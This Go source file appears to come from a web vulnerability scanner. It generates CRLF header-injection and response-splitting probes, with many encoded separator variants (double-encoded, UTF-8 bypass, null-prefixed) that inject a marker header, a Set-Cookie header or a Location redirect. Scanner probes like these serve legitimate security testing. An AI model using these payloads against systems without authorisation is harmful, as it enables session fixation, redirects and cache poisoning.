package payload

import (
	"crypto/rand"
	"encoding/hex"
)

func token() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "00000000"
	}
	return hex.EncodeToString(buffer)
}

type Probe struct {
	Header  string
	Value   string
	Encoded string
}

type RawProbe struct {
	Header   string
	Value    string
	Injected string
}

func HeaderProbes() []RawProbe {
	mark := token()
	header := "x-splice-" + mark
	value := "spliced" + mark
	separators := []string{"\r\n", "\n", "\r", "\r\n\t", "\r\n "}
	var out []RawProbe
	for _, separator := range separators {
		out = append(out, RawProbe{
			Header:   header,
			Value:    value,
			Injected: "probe" + separator + header + ": " + value,
		})
	}
	return out
}

func Probes() []Probe {
	mark := token()
	header := "x-splice-" + mark
	value := "spliced" + mark
	separators := []string{
		"%0d%0a",
		"%0D%0A",
		"%0d%0a%20",
		"%23%0d%0a",
		"%3f%0d%0a",
		"%0a",
		"%0d",
		"%09%0d%0a",
		"%e5%98%8a%e5%98%8d",
		"%250d%250a",
		"%25250d%25250a",
		"%u000d%u000a",
		"%0d%0a%0d%0a",
		"%00%0d%0a",
	}
	spaced := header + "%3a%20" + value
	nospace := header + "%3a" + value
	tabbed := header + "%3a%09" + value
	cookieHost := "splice" + mark
	location := "https://" + cookieHost + ".example"
	var out []Probe
	for _, separator := range separators {
		out = append(out, Probe{Header: header, Value: value, Encoded: separator + spaced})
		out = append(out, Probe{Header: header, Value: value, Encoded: separator + nospace})
		out = append(out, Probe{Header: header, Value: value, Encoded: separator + tabbed})
		out = append(out, Probe{Header: "set-cookie", Value: cookieHost, Encoded: separator + "set-cookie%3a%20" + cookieHost + "=1"})
		out = append(out, Probe{Header: "location", Value: location, Encoded: separator + "Location%3a%20" + location})
	}
	return out
}
